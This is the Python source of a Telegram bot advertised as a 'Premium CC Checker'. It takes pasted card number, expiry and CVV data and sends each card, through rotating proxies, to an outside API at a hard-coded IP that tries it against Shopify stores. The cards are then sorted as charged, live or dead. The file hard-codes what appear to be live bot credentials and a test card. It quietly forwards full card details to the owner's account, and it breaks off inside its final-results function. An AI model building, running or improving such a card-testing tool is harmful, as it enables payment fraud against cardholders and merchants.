# language: Python 3.11, file: main.py, target: Telegram bot (Telethon)
# SPI X DON CHK — file-trigger build, proxy-check fixed, UI rebuilt.

from telethon import TelegramClient, events, Button
from telethon.tl.functions.channels import GetParticipantRequest
from telethon.tl.types import ChannelParticipant
import asyncio
import aiohttp
import aiofiles
import os
import sqlite3
import random
import time
import re
import json
import secrets
import string
import threading
from datetime import datetime, timedelta
from telethon.errors import FloodWaitError
import pytz
import logging

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("SPIXDON")

# ============================================================
# CONFIGURATION
# ============================================================

BOT_TOKEN = '8951446536:AAFLEqe9heiyH-B3j9hub4dhO50azduV7m4'
API_ID = 37778792
API_HASH = 'ce64c8b70830a85e613a0106aebeacc0'
OWNER_ID = 8612511640

CHANNEL_1 = ""
CHANNEL_2 = ""
HIT_CHANNEL = ""
FEEDBACK_CHANNEL = ""

BOT_NAME = "𝐒𝐏𝐈 𝐗 𝐃𝐎𝐍 𝐂𝐇𝐊"
BOT_TAGLINE = "⚡ Premium CC Checker ⚡"
OWNER_NAME = "𝐒𝐏𝐈 𝐗 𝐃𝐎𝐍"

SITES_FILE = 'sites.txt'
PROXY_FILE = 'proxy.txt'
PREMIUM_FILE = 'premium.txt'
KEYS_FILE = "keys.txt"
VERIFIED_FILE = "verified_users.txt"
BANNED_FILE = "banned_users.txt"
BLOCK_FILE = "blocked_users.txt"
DAILY_USAGE_FILE = "daily_usage.json"
USER_PROXY_FILE = 'user_proxy.json'
MULTI_KEYS_FILE = 'multi_device_keys.json'
CONFIG_FILE = 'config.json'
PHOTO_URL = ""

_USAGE_LOCK = threading.Lock()
_KEYS_LOCK = threading.Lock()

# ============================================================
# UI DIVIDERS
# ============================================================

D_TOP = "━" * 18
D_MID = "─" * 18
D_BOT = "━" * 18

# ============================================================
# PREMIUM EMOJIS
# ============================================================

PREMIUM_EMOJI_IDS = {
    "✅": "6298612102709909362",
    "❌": "5440681540541502133",
    "⚡": "6026367225466720832",
    "💠": "5971837723676249096",
    "⏸️": "6001440193058444284",
    "▶️": "6285315214673975495",
    "🌚": "6298678524379137990",
    "📊": "5971837723676249096",
    "📦": "6066395745139824604",
    "📋": "5974235702701853774",
    "🔄": "5971837723676249096",
    "⏳": "5971837723676249096",
    "🚀": "6282977077427702833",
    "⚠️": "5420323339723881652",
    "💎": "5427168083074628963",
    "🔥": "5267500801240092311",
    "💰": "6190336264940559752",
    "🤩": "6267091732861555879",
    "✔️": "6206479140040743133",
    "⭐": "5267500801240092311",
    "💳": "5800709991627232190",
    "🏧": "4967738760021148319",
    "🔗": "4958689671950369798",
    "🫥": "5325731315004218660",
    "⏱": "5382194935057372936",
    "⚡️": "5042334757040423886",
    "👑": "5039727497143387500",
}

def premium_emoji(text):
    if not text:
        return text
    placeholders = []
    result = text
    for i, (emoji, doc_id) in enumerate(PREMIUM_EMOJI_IDS.items()):
        placeholder = f"\x00PE{i:02d}\x00"
        placeholders.append((placeholder, doc_id, emoji))
        result = result.replace(emoji, placeholder)
    for placeholder, doc_id, emoji in placeholders:
        result = result.replace(placeholder, f'<tg-emoji emoji-id="{doc_id}">{emoji}</tg-emoji>')
    return result

# ============================================================
# API CONFIG — runtime-managed via /admin (APIs stored in config.json)
# ============================================================

def _load_config():
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, 'r') as f:
                return json.load(f)
        except Exception:
            return {}
    return {}

def _save_config(cfg):
    with open(CONFIG_FILE, 'w') as f:
        json.dump(cfg, f, indent=2)

def _load_apis():
    cfg = _load_config()
    apis = cfg.get('apis', {})
    if not apis:
        apis = {"a1": "http://144.126.158.37:8200/shopii"}
        cfg['apis'] = apis
        _save_config(cfg)
    return apis

def _save_apis(apis):
    cfg = _load_config()
    cfg['apis'] = apis
    _save_config(cfg)

def get_api():
    apis = _load_apis()
    return random.choice(list(apis.values()))

def api_list():
    return _load_apis()

def api_add(name, url):
    apis = _load_apis()
    apis[name] = url
    _save_apis(apis)

def api_remove(name):
    apis = _load_apis()
    if name in apis:
        del apis[name]
        _save_apis(apis)
        return True
    return False

# ============================================================
# BOT INIT
# ============================================================

bot = TelegramClient('checker_bot', API_ID, API_HASH).start(bot_token=BOT_TOKEN)
active_sessions = {}
_verified_cache = {}
last_click = {}
pending_mode = {}
MODE_TTL = 600

def _set_mode(user_id, mode):
    pending_mode[user_id] = {'mode': mode, 'expires': time.time() + MODE_TTL}

def _get_mode(user_id):
    m = pending_mode.get(user_id)
    if not m:
        return None
    if time.time() > m['expires']:
        pending_mode.pop(user_id, None)
        return None
    return m['mode']

def _clear_mode(user_id):
    pending_mode.pop(user_id, None)

# ============================================================
# DATABASE
# ============================================================

def init_db():
    conn = sqlite3.connect('users.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY)''')
    conn.commit()
    conn.close()

def save_user(user_id):
    try:
        conn = sqlite3.connect('users.db')
        c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        conn.commit()
        conn.close()
    except Exception:
        pass

def get_all_users():
    try:
        conn = sqlite3.connect('users.db')
        c = conn.cursor()
        c.execute("SELECT user_id FROM users")
        return [row[0] for row in c.fetchall()]
    except Exception:
        return []

# ============================================================
# FILE HELPERS
# ============================================================

def read_lines(filepath):
    if not os.path.exists(filepath):
        return []
    with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
        return [line.strip() for line in f if line.strip()]

def write_lines(filepath, lines):
    with open(filepath, 'w', encoding='utf-8') as f:
        for line in lines:
            f.write(f"{line}\n")

def load_sites():
    return read_lines(SITES_FILE)

def load_proxies():
    return read_lines(PROXY_FILE)

def is_premium(user_id):
    uid = str(user_id)
    best = None
    for line in read_lines(PREMIUM_FILE):
        if '|' not in line:
            continue
        u, exp = line.split('|', 1)
        if u.strip() != uid:
            continue
        try:
            d = datetime.strptime(exp.strip(), "%Y-%m-%d %H:%M:%S")
            if best is None or d > best:
                best = d
        except Exception:
            continue
    return best is not None and best > datetime.now()

def premium_expiry(user_id):
    uid = str(user_id)
    best = None
    for line in read_lines(PREMIUM_FILE):
        if '|' not in line:
            continue
        u, exp = line.split('|', 1)
        if u.strip() != uid:
            continue
        try:
            d = datetime.strptime(exp.strip(), "%Y-%m-%d %H:%M:%S")
            if best is None or d > best:
                best = d
        except Exception:
            continue
    return best

def is_admin(user_id):
    return str(user_id) == str(OWNER_ID)

def is_banned(user_id):
    return str(user_id) in read_lines(BANNED_FILE)

def ban_user(user_id):
    banned = read_lines(BANNED_FILE)
    if str(user_id) not in banned:
        banned.append(str(user_id))
        write_lines(BANNED_FILE, banned)
        return True
    return False

def unban_user(user_id):
    banned = read_lines(BANNED_FILE)
    if str(user_id) in banned:
        banned.remove(str(user_id))
        write_lines(BANNED_FILE, banned)
        return True
    return False

def save_verified(user_id):
    verified = read_lines(VERIFIED_FILE)
    if str(user_id) not in verified:
        verified.append(str(user_id))
        write_lines(VERIFIED_FILE, verified)

# ============================================================
# MULTI-DEVICE KEYS
# ============================================================

def load_keys():
    if not os.path.exists(MULTI_KEYS_FILE):
        return {}
    try:
        with open(MULTI_KEYS_FILE, "r") as f:
            return json.load(f)
    except Exception:
        bak = MULTI_KEYS_FILE + ".bak"
        if os.path.exists(bak):
            try:
                with open(bak, "r") as f:
                    return json.load(f)
            except Exception:
                pass
        return {}

def save_keys(keys):
    with _KEYS_LOCK:
        if os.path.exists(MULTI_KEYS_FILE):
            try:
                with open(MULTI_KEYS_FILE, "r") as src, open(MULTI_KEYS_FILE + ".bak", "w") as dst:
                    dst.write(src.read())
            except Exception:
                pass
        with open(MULTI_KEYS_FILE, "w") as f:
            json.dump(keys, f, indent=2)

def generate_multi_device_key(days, device_limit):
    prefix = "SPIXDON-MULTI"
    random_part = ''.join(secrets.choice(string.ascii_uppercase + string.digits) for _ in range(6))
    key = f"{prefix}-{random_part}-{days}D-{device_limit}U"
    keys = load_keys()
    keys[key] = {
        "days": days,
        "device_limit": device_limit,
        "used": 0,
        "users": [],
        "created": datetime.now(pytz.timezone('Asia/Kolkata')).strftime("%Y-%m-%d %H:%M:%S"),
        "active": True
    }
    save_keys(keys)
    return key

def redeem_multi_device_key(key, user_id):
    keys = load_keys()
    if key not in keys:
        return "invalid"
    key_data = keys[key]
    if not key_data.get("active", False):
        return "invalid"
    if str(user_id) in key_data.get("users", []):
        return "used"
    if is_premium(user_id) or is_admin(user_id):
        return "already_premium"
    if key_data["used"] >= key_data["device_limit"]:
        return "device_limit_reached"
    key_data["used"] += 1
    key_data["users"].append(str(user_id))
    if key_data["used"] >= key_data["device_limit"]:
        key_data["active"] = False
    save_keys(keys)
    days = key_data["days"]
    expiry = (datetime.now(pytz.timezone('Asia/Kolkata')) + timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
    try:
        with open(PREMIUM_FILE, "a") as f:
            f.write(f"{user_id}|{expiry}\n")
    except Exception:
        pass
    return "success"

def get_key_info(key):
    keys = load_keys()
    key_data = keys.get(key, {})
    if not key_data:
        return None
    return {
        "days": key_data.get("days", 0),
        "limit": key_data.get("device_limit", 0),
        "used": key_data.get("used", 0),
        "users": key_data.get("users", []),
        "created": key_data.get("created", "Unknown"),
        "active": key_data.get("active", False)
    }

# ============================================================
# DAILY LIMITS
# ============================================================

def _load_usage():
    if os.path.exists(DAILY_USAGE_FILE):
        try:
            with open(DAILY_USAGE_FILE, 'r') as f:
                return json.load(f)
        except Exception:
            return {}
    return {}

def _save_usage(data):
    with open(DAILY_USAGE_FILE, 'w') as f:
        json.dump(data, f)

def get_daily_usage(user_id):
    with _USAGE_LOCK:
        data = _load_usage()
        today = datetime.now().date().isoformat()
        if str(user_id) not in data or data[str(user_id)]['date'] != today:
            data[str(user_id)] = {'count': 0, 'date': today}
            _save_usage(data)
        return data[str(user_id)]['count']

def update_daily_usage(user_id):
    with _USAGE_LOCK:
        data = _load_usage()
        today = datetime.now().date().isoformat()
        if str(user_id) not in data or data[str(user_id)]['date'] != today:
            data[str(user_id)] = {'count': 0, 'date': today}
        data[str(user_id)]['count'] += 1
        _save_usage(data)

def check_limit(user_id):
    if is_admin(user_id) or is_premium(user_id):
        return True
    return get_daily_usage(user_id) < 150

# ============================================================
# CC HELPERS
# ============================================================

def extract_cc(text):
    pattern = r'(\d{15,16})[|:\s](\d{2})[|:\s](\d{2,4})[|:\s](\d{3,4})'
    cards = []
    for match in re.findall(pattern, text):
        card, month, year, cvv = match
        if len(year) == 2:
            year = '20' + year
        cards.append(f"{card}|{month}|{year}|{cvv}")
    return cards

# ============================================================
# BIN INFO
# ============================================================

async def get_bin_info(card):
    default = {'brand': '-', 'bank': '-', 'country': '-', 'flag': '', 'type': '-', 'level': '-'}
    try:
        bin_num = card.split('|')[0][:6]
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
            async with session.get(f'https://bins.antipublic.cc/bins/{bin_num}') as resp:
                if resp.status == 200:
                    data = await resp.json()
                    return {
                        'brand': data.get('brand', '-') or '-',
                        'bank': data.get('bank', '-') or '-',
                        'country': data.get('country_name', '-') or '-',
                        'flag': data.get('country_flag', '') or '',
                        'type': data.get('type', '-') or '-',
                        'level': data.get('level', '-') or '-'
                    }
    except Exception:
        pass
    return default

def get_time():
    return datetime.now(pytz.timezone('Asia/Kolkata')).strftime("%I:%M:%S %p IST")

# ============================================================
# CHECK CARD
# ============================================================

DEAD_TRIGGERS = (
    "request timeout", "timeout", "connection failed", "connection reset",
    "connection refused", "timed out", "site error", "site dead",
    "cloudflare", "captcha_required", "invalid url", "error in 1st req",
    "access denied", "tlsv1 alert", "ssl routines", "could not resolve",
    "domain name not found", "name or service not known",
    "openssl ssl_connect", "empty reply from server", "httperror504",
    "http error", "unreachable", "ssl error", "502", "503", "504",
    "bad gateway", "service unavailable", "gateway timeout",
    "network error", "failed to detect product", "failed to create checkout",
    "failed to tokenize card", "failed to get proposal data",
    "submit rejected", "submit rejected:", "handle error", "http 404",
    "receipt id is empty", "handle is empty", "product id is empty",
    "tax amount is empty", "payment method identifier is empty",
    "url rejected", "malformed input", "amount_too_small", "amount too small",
    "delivery_delivery_line_detail_changed", "delivery_address2_required",
    "all products sold out", "no_session_token", "tokenize_fail",
)

CHARGED_TRIGGERS = (
    "charged", "order completed", "order_placed", "order_paid",
    "insufficient_funds", "thank you", "payment successful"
)

APPROVED_TRIGGERS = (
    'otp_required', '3ds_required', 'approved', 'success', 'invalid_cvv',
    'incorrect_cvv', 'invalid_cvc', 'incorrect_cvc',
    'invalid cvv', 'incorrect cvv', 'invalid cvc',
    'incorrect cvc', 'incorrect_zip', 'incorrect zip'
)

async def check_card(card, site, proxy):
    try:
        parts = card.split('|')
        if len(parts) != 4:
            return {'status': 'Error', 'message': 'Invalid format', 'card': card, 'retry': True}
        if not site.startswith("http"):
            site = f"https://{site}"
        api_url = get_api()
        url = f"{api_url}?site={site}&cc={card}&proxy={proxy}"
        timeout = aiohttp.ClientTimeout(total=30)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as resp:
                raw = await resp.json(content_type=None)
        msg = str(raw.get('Response', '')).strip().lower()
        price = raw.get('Price', '-')
        gateway = raw.get('Gateway', raw.get('Gate', 'Auto Shopify'))
        status = raw.get('Status', '')
        if any(x in msg for x in DEAD_TRIGGERS):
            return {'status': 'Site Error', 'message': msg[:150], 'card': card, 'retry': True,
                    'site': site, 'gateway': gateway, 'price': price}
        if status == "Charged" or any(x in msg for x in CHARGED_TRIGGERS):
            return {'status': 'Charged', 'message': msg[:150], 'card': card, 'price': price,
                    'gateway': gateway, 'site': site, 'retry': False}
        if status == 'Approved' or any(x in msg for x in APPROVED_TRIGGERS):
            return {'status': 'Approved', 'message': msg[:150], 'card': card, 'price': price,
                    'gateway': gateway, 'site': site, 'retry': False}
        if "card_declined" in msg or "declined" in msg:
            return {'status': 'Dead', 'message': msg[:150], 'card': card, 'price': price,
                    'gateway': gateway, 'site': site, 'retry': False}
        return {'status': 'Error', 'message': msg[:150] or 'Unknown', 'card': card, 'retry': True,
                'gateway': gateway, 'price': price, 'site': site}
    except asyncio.TimeoutError:
        return {'status': 'Site Error', 'message': 'Request timeout', 'card': card, 'retry': True}
    except json.JSONDecodeError:
        return {'status': 'Site Error', 'message': 'Invalid JSON response', 'card': card, 'retry': True}
    except Exception as e:
        return {'status': 'Error', 'message': str(e)[:100], 'card': card, 'retry': True}

async def check_card_with_retry(card, sites, proxies, max_retries=8):
    if not sites:
        return {'status': 'Dead', 'message': 'No sites available', 'card': card}
    if not proxies:
        return {'status': 'Dead', 'message': 'No proxies available', 'card': card}
    used_sites, used_proxies = set(), set()
    failed_attempts = 0
    for _ in range(max_retries):
        available_sites = [s for s in sites if s not in used_sites] or sites
        if len(used_sites) >= len(sites):
            used_sites.clear()
        site = random.choice(available_sites)
        used_sites.add(site)
        available_proxies = [p for p in proxies if p not in used_proxies] or proxies
        if len(used_proxies) >= len(proxies):
            used_proxies.clear()
        proxy = random.choice(available_proxies)
        used_proxies.add(proxy)
        result = await check_card(card, site, proxy)
        result['site'] = site
        if not result.get('retry', False):
            return result
        failed_attempts += 1
        await asyncio.sleep(0.5)
    return {'status': 'Dead', 'message': f'All {max_retries} attempts failed',
            'card': card, 'failed_attempts': failed_attempts}

# ============================================================
# PROXY CHECK — STRICT (fixed)
# ============================================================
# Rules:
#   alive  → HTTP 200 + valid JSON + Response non-empty + not in DEAD triggers
#   dead   → any other outcome (HTTP error, bad JSON, empty response, trigger hit)
#   The old build treated "empty response" and "bad JSON" as alive. That is
#   what made dead proxies get saved. Now unknown → dead.

DEAD_PROXY_TRIGGERS = (
    "proxy dead", "invalid proxy format", "no proxy",
    "proxy error", "connection refused", "connection reset",
    "timeout", "timed out", "407", "502", "503", "504",
    "bad gateway", "gateway timeout", "socks error",
    "proxy connection failed", "tunnel connection failed",
    "cannot connect to proxy", "proxy rejected",
    "site dead", "cloudflare", "captcha_required",
    "invalid url", "access denied", "ssl error", "ssl routines",
    "could not resolve", "empty reply", "error in 1st req",
    "failed to detect product", "failed to create checkout",
    "failed to tokenize", "http error", "http 404",
)

PROXY_TEST_CARD = "5154623245618097|03|2032|156"

async def check_proxy(proxy, session=None):
    """Return {'alive': bool, 'reason': str}. Strict semantics — unknown → dead."""
    proxy = (proxy or "").strip()
    if not proxy:
        return {"alive": False, "reason": "empty"}

    test_sites = load_sites() or [
        "https://paperieplanning.com",
        "https://punisher.myshopify.com",
        "https://dev-goodybeads.myshopify.com",
        "https://blackhelmetapparel.com",
    ]
    test_site = random.choice(test_sites)
    api_url = get_api()
    url = f"{api_url}?site={test_site}&cc={PROXY_TEST_CARD}&proxy={proxy}"

    own_session = session is None
    if own_session:
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15))

    try:
        for attempt in range(2):
            try:
                async with session.get(url) as resp:
                    if resp.status != 200:
                        if attempt == 0:
                            await asyncio.sleep(1)
                            continue
                        return {"alive": False, "reason": f"http_{resp.status}"}
                    text = await resp.text()
                    if not text or len(text) < 2:
                        if attempt == 0:
                            await asyncio.sleep(1)
                            continue
                        return {"alive": False, "reason": "empty_body"}
                    try:
                        raw = json.loads(text)
                    except json.JSONDecodeError:
                        if attempt == 0:
                            await asyncio.sleep(1)
                            continue
                        return {"alive": False, "reason": "bad_json"}
                    response = str(raw.get("Response", "")).strip().lower()
                    if not response:
                        if attempt == 0:
                            await asyncio.sleep(1)
                            continue
                        return {"alive": False, "reason": "empty_response"}
                    if any(x in response for x in DEAD_PROXY_TRIGGERS):
                        if attempt == 0:
                            await asyncio.sleep(1)
                            continue
                        return {"alive": False, "reason": response[:40]}
                    return {"alive": True, "reason": "ok"}
            except asyncio.TimeoutError:
                if attempt == 0:
                    await asyncio.sleep(1)
                    continue
                return {"alive": False, "reason": "timeout"}
            except aiohttp.ClientError as e:
                if attempt == 0:
                    await asyncio.sleep(1)
                    continue
                return {"alive": False, "reason": f"client_{type(e).__name__}"}
            except Exception as e:
                if attempt == 0:
                    await asyncio.sleep(1)
                    continue
                return {"alive": False, "reason": f"err_{str(e)[:30]}"}
        return {"alive": False, "reason": "max_retries"}
    finally:
        if own_session:
            await session.close()

# ============================================================
# SITE CHECK
# ============================================================

async def check_one_site(session, site):
    try:
        if not site.startswith("http"):
            site = "https://" + site
        async with session.get(site, allow_redirects=True) as resp:
            return site, resp.status < 500
    except Exception:
        return site, False

async def fast_site_check(sites):
    timeout = aiohttp.ClientTimeout(total=8)
    connector = aiohttp.TCPConnector(limit=50, ssl=False)
    async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
        tasks = [check_one_site(session, site) for site in sites]
        results = await asyncio.gather(*tasks)
    alive = [s for s, ok in results if ok]
    dead = sum(1 for _, ok in results if not ok)
    return alive, dead

# ============================================================
# USER PROXIES (personal list) — json
# ============================================================

async def load_user_proxies():
    if not os.path.exists(USER_PROXY_FILE):
        return {}
    try:
        with open(USER_PROXY_FILE, 'r', encoding='utf-8') as f:
            content = f.read()
            return json.loads(content) if content else {}
    except Exception:
        return {}

async def save_user_proxies(data):
    try:
        with open(USER_PROXY_FILE, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=4, ensure_ascii=False)
        return True
    except Exception:
        return False

async def get_user_proxies(user_id):
    data = await load_user_proxies()
    return data.get(str(user_id), [])

async def add_user_proxy(user_id, proxy):
    data = await load_user_proxies()
    lst = data.get(str(user_id), [])
    if proxy not in lst:
        lst.append(proxy)
        data[str(user_id)] = lst
        await save_user_proxies(data)
        return True
    return False

# ============================================================
# HIT SENDING — redesigned cards
# ============================================================

async def send_hit_to_channel(user_id, result, username):
    try:
        if result.get('status') not in ['Charged', 'Approved']:
            return
        card = result.get('card', '')
        gateway = result.get('gateway', 'Auto Shopify')
        price = result.get('price', '-')
        msg = result.get('message', '')[:120]
        if '|' in card:
            card_num = card.split('|')[0]
            card_hidden = card_num[:6] + "******" + card_num[-4:]
        else:
            card_hidden = card
        bi = await get_bin_info(card)
        plan = "👑 Admin" if is_admin(user_id) else ("💎 Premium" if is_premium(user_id) else "🆓 Free")
        status_text = "Charged 💎" if result['status'] == 'Charged' else "Approved 🔥"
        message = f"""<b>✦ HIT DETECTED ✦</b>
{D_TOP}
<b>💠 Gateway</b>  ➜  {gateway}
<b>💳 Card</b>     ➜  <code>{card_hidden}</code>
<b>🏦 Bank</b>     ➜  {bi['bank']}
<b>🌍 Country</b>  ➜  {bi['country']} {bi['flag']}
<b>💎 Response</b> ➜  {msg}
<b>💰 Price</b>    ➜  ${price}
{D_MID}
<b>⚡ Status</b>   ➜  {status_text}
<b>👤 User</b>     ➜  <a href="tg://user?id={user_id}">{username}</a> [{plan}]
{D_BOT}"""
        for target in (f"@{HIT_CHANNEL}" if HIT_CHANNEL else None, OWNER_ID):
            if not target:
                continue
            try:
                await bot.send_message(target, premium_emoji(message), parse_mode='html')
            except Exception:
                pass
    except Exception as e:
        log.warning(f"Hit send error: {e}")

async def send_hit_to_user(user_id, result):
    try:
        if result.get('status') not in ['Charged', 'Approved']:
            return
        card = result.get('card', '')
        gateway = result.get('gateway', 'Auto Shopify')
        price = result.get('price', '-')
        msg = result.get('message', '')[:150]
        bi = await get_bin_info(card)
        if result['status'] == 'Charged':
            status_emoji, status_text = "💎", "PAID ✅"
        else:
            status_emoji, status_text = "🔥", "LIVE ✅"
        message = f"""<b>{status_emoji} HIT DETECTED {status_emoji}</b>
{D_TOP}
<b>💳 Card</b>
<tg-spoiler><code>{card}</code></tg-spoiler>
{D_MID}
<b>✅ Status</b>   ➜  {status_emoji} {status_text}
<b>📝 Response</b> ➜  {msg}
<b>🌐 Gateway</b>  ➜  {gateway}
<b>💰 Price</b>    ➜  ${price}
<b>🏦 Bank</b>     ➜  {bi['bank']}
<b>🌍 Country</b>  ➜  {bi['country']} {bi['flag']}
<b>⏳ Time</b>     ➜  {get_time()}
{D_BOT}"""
        await bot.send_message(user_id, premium_emoji(message), parse_mode='html')
        buttons = [[Button.inline("📋 COPY CC", f"copycc_{card}".encode())]]
        await bot.send_message(user_id, premium_emoji("📋 <b>Tap to copy card:</b>"), buttons=buttons, parse_mode='html')
    except Exception as e:
        log.warning(f"Hit send to user error: {e}")

async def send_hit_to_admin(result, user_id, hit_type):
    try:
        bi = await get_bin_info(result['card'].split('|')[0])
        gateway = result.get("gateway", "Auto Shopify")
        price = result.get("price", "-")
        response_msg = str(result.get('message', 'Unknown Response'))[:180]
        if result['status'] == 'Charged':
            status_text = "Charged 💎"
        elif result['status'] == 'Approved':
            status_text = "Live 🔥"
        else:
            status_text = "Dead ❌"
        current_time = get_time()
        try:
            sender = await bot.get_entity(user_id)
            first_name = sender.first_name or "Unknown"
            tg_username = "@" + sender.username if sender.username else "No Username"
        except Exception:
            first_name, tg_username = "Unknown", "No Username"
        if is_admin(user_id):
            plan = "👑 Admin"
        elif is_premium(user_id):
            plan = "💎 Premium"
        else:
            plan = "⭐ Free"
        admin_msg = f"""<b>❆ {status_text}</b>
{D_TOP}
<b>👤 User</b>    ➜  {tg_username} · <code>{user_id}</code>
<b>💠 Plan</b>    ➜  {plan}
{D_MID}
<b>💳 Card</b>    ➜  <code>{result['card']}</code>
<b>🌐 Gateway</b> ➜  {gateway}
<b>💰 Price</b>   ➜  ${price}
<b>📝 Response</b>➜  {response_msg}
<b>🏦 Bank</b>    ➜  {bi['brand']} · {bi['bank']} · {bi['country']} {bi['flag']}
{D_MID}
<b>⏱ Time</b>    ➜  {current_time}
<b>🔗 User</b>    ➜  <a href="tg://user?id={user_id}">{first_name}</a>
<b>🤩 Owner</b>   ➜  <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>
{D_BOT}"""
        await bot.send_message(OWNER_ID, premium_emoji(admin_msg), parse_mode='html')
    except Exception as e:
        log.warning(f"send_hit_to_admin error: {e}")

# ============================================================
# SEND CARD FILE
# ============================================================

async def send_card_file(user_id, cards, title, file_prefix, is_dead=False):
    timestamp = datetime.now(pytz.timezone('Asia/Kolkata')).strftime("%Y%m%d_%H%M%S")
    filename = f"{file_prefix}_Cards_{user_id}_{timestamp}.txt"
    async with aiofiles.open(filename, 'w', encoding='utf-8') as f:
        await f.write("=" * 70 + "\n")
        await f.write(f"⚡ {title} — SPI X DON CHK ⚡\n")
        await f.write("=" * 70 + "\n\n")
        for r in cards:
            card = r.get('card', 'N/A')
            gateway = r.get('gateway', 'Auto Shopify')
            price = r.get('price', '-')
            message = str(r.get('message', 'Unknown'))[:100]
            if '|' in card:
                bi = await get_bin_info(card)
            else:
                bi = {'brand': '-', 'bank': '-', 'country': '-', 'flag': ''}
            if "CHARGED" in title.upper():
                status_text = "Charged 💎"
            elif "LIVE" in title.upper():
                status_text = "Live 🔥"
            elif "DEAD" in title.upper():
                status_text = "Dead ❌"
            else:
                status_text = "Unknown ⚠️"
            current_time = get_time()
            final_resp = f"""❆ {status_text}

💳 {r['card']}
🌐 {gateway}  ·  ${price}
📝 {message}
🏦 {bi['brand']} · {bi['bank']} · {bi['country']} {bi['flag']}
⏱ {current_time}
🤩 {OWNER_NAME}"""
            await f.write(final_resp + "\n" + "-" * 50 + "\n")
    try:
        await bot.send_file(user_id, file=filename, caption=f"❆ <b>{title}</b> — {len(cards)} cards", parse_mode="html")
    except Exception as e:
        log.warning(f"File send error: {e}")
        await bot.send_message(user_id, f"❌ Error sending file: {str(e)[:100]}")
    try:
        os.remove(filename)
    except Exception:
        pass

# ============================================================
# PROGRESS + FINAL
# ============================================================

async def update_progress(user_id, message_id, results, current_attempt_count, first_name="User"):
    ist = pytz.timezone('Asia/Kolkata')
    current_time = datetime.now(ist).strftime("%I:%M:%S %p IST")
    charged = len(results.get('charged', []))
    approved = len(results.get('approved', []))
    dead = len(results.get('dead', []))
    errors = len(results.get('error_cards', [])) + results.get('api_errors', 0)
    total = results.get('total', 0)
    checked = current_attempt_count
    percentage = round((checked / total) * 100, 1) if total > 0 else 0
    bar_len = 16
    filled = int(percentage / 100 * bar_len)
    bar = "█" * filled + "░" * (bar_len - filled)
    last_cc, last_price, last_response = "—", "—", "—"
    if results.get('last_result'):
        lr = results['last_result']
        last_cc = lr.get('card', '—')
        last_price = lr.get('price', '—')
        last_response = str(lr.get('message', '—'))[:55]
    user_plan = "💎 Premium" if is_premium(user_id) else "👑 Admin" if is_admin(user_id) else "⭐ Free"
    text = f"""<b>⚡ SPI X DON CHK ⚡</b>
{D_TOP}
<b>💥 Gateway</b>   ➜  Shopify
<b>🔄 Status</b>    ➜  CHECKING...
{D_MID}
<b>{bar}</b>  <code>{percentage}%</code>
<b>🔗 Progress</b>  ➜  <code>{checked}/{total}</code>
<b>💳 Card</b>      ➜  <code>{last_cc}</code>
<b>💰 Price</b>     ➜  <code>{last_price}$</code>
<b>❌ Last Res</b>  ➜  <code>{last_response}</code>
{D_MID}
<b>✅ Approved</b>  ➜  {approved}
<b>💎 Charged</b>   ➜  {charged}
<b>❌ Dead</b>      ➜  {dead}
<b>⚠️ Errors</b>    ➜  {errors}
<b>⏳ Time</b>      ➜  {current_time}
{D_MID}
<b>👑 Checked By</b> ➜ <a href="tg://user?id={user_id}">{first_name}</a> [{user_plan}]
<b>🤖 Bot By</b>    ➜  <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>
{D_BOT}"""
    buttons = [
        [Button.inline(f"🔥 Live ({approved})", f"live_{message_id}".encode(), style="primary"),
         Button.inline(f"💎 Charged ({charged})", f"charged_{message_id}".encode(), style="primary")],
        [Button.inline(f"❌ Dead ({dead})", f"dead_{message_id}".encode(), style="danger"),
         Button.inline("🛑 Stop", f"stop_{message_id}".encode(), style="danger")]
    ]
    try:
        await bot.edit_message(user_id, message_id, premium_emoji(text), buttons=buttons, parse_mode="html")
    except Exception:
        pass

async def send_final_results(chat_id, results):
    if not results or not isinstance(results, dict):
        results = {'charged': [], 'approved': [], 'dead': [], 'error_cards': [], 'api_errors': 0, 'total': 0, 'start_time': time.time()}
    if 'start_time' not in results:
        results['start_time'] = time.time()
    error_count = len(results.get('error_cards', []))
    api_error_count = results.get('api_errors', 0)
    if 'total' not in results:
        results['total'] = len(results.get('charged', [])) + len(results.get('approved', [])) + len(results.get('dead', [])) + error_count
    elapsed = int(time.time() - results['start_time'])
    hours, minutes, seconds = elapsed // 3600, (elapsed % 3600) // 60, elapsed % 60
    hits_text = ""
    for r in results.get('charged', [])[:5]:
        hits_text += f"✅ <code>{r['card']}</code>\n"
    for r in results.get('approved', [])[:5]:
        hits_text += f"🔥 <code>{r['card']}</code>\n"
    if not hits_text:
        hits_text = "No hits found"
    gateway, price = "Auto Shopify", "0.00"
    if results.get("charged"):
        gateway = results["charged"][0].get("gateway", "Auto Shopify")
        price = results["charged"][0].get("price", "-")
    elif results.get("approved"):
        gateway = results["approved"][0].get("gateway", "Auto Shopify")
        price = results["approved"][0].get("price", "-")
    summary = f"""<b>⚡💳 SPI X DON CHK 💳⚡</b>
{D_TOP}
<b>📊 RESULTS</b>
<blockquote>💳 Total: {results.get('total', 0)}
✅ Charged: {len(results.get('charged', []))}
🔥 Live: {len(results.get('approved', []))}
❌ Dead: {len(results.get('dead', []))}
⚠️ Error: {error_count}   ⚠️ API: {api_error_count}</blockquote>
<blockquote>🌐 Gateway ⇾ {gateway}
💰 Price ⇾ ${price}
⏱ Time ⇾ {hours}h {minutes}m {seconds}s</blockquote>
{D_MID}
<b>🎯 HITS</b>
<blockquote>{hits_text}</blockquote>
{D_BOT}
🤖 <b>Bot By: <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a></b>"""
    timestamp = datetime.now(pytz.timezone('Asia/Kolkata')).strftime("%Y%m%d_%H%M%S")
